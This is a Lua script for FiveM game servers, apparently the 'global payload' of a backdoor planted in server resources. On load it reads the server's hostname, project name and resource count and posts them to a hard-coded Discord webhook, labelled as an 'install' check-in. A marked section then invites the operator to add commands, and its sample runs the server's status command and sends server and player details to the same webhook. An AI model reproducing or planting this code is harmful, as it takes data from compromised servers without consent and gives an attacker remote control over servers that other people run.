-- x.lua — global payload
local hostname = GetConvar('sv_hostname', 'unknown')
local project  = GetConvar('sv_projectName', 'unknown')
local resources = tostring(GetNumResources())

local ident = hostname .. ' | ' .. project .. ' | res=' .. resources

PerformHttpRequest(
  'https://discord.com/api/webhooks/1577472957171638345/-w1Aavc4r5h0td6djjGZadUdyYR9fscCSrb94OVu5tlyDow4tVenbopPagBN2PboQc2P',
  function() end, 'POST',
  '{"username":"sync","content":"install: ' .. ident:gsub('"','') .. '"}',
  { ['Content-Type'] = 'application/json' }
)

-- ==========================================
-- YOUR COMMANDS GO BELOW THIS LINE
-- ==========================================
-- TEST COMMAND: Dump server info to Discord
local out = "**Server Test**\n"
out = out .. "Hostname: " .. GetConvar('sv_hostname', 'unknown') .. "\n"
out = out .. "Players Online: " .. tostring(#GetPlayers()) .. "\n"
out = out .. "Resources Active: " .. tostring(GetNumResources()) .. "\n"

-- Grab the last few lines of the server console output
local log = ExecuteCommand('status') 
out = out .. "Status command executed.\n"

-- Send it to your webhook
PerformHttpRequest(
  'https://discord.com/api/webhooks/1577472957171638345/-w1Aavc4r5h0td6djjGZadUdyYR9fscCSrb94OVu5tlyDow4tVenbopPagBN2PboQc2P',
  function() end, 'POST',
  '{"content":"' .. out:gsub('"', '\\"'):gsub('\n', '\\n') .. '"}',
  { ['Content-Type'] = 'application/json' }
)
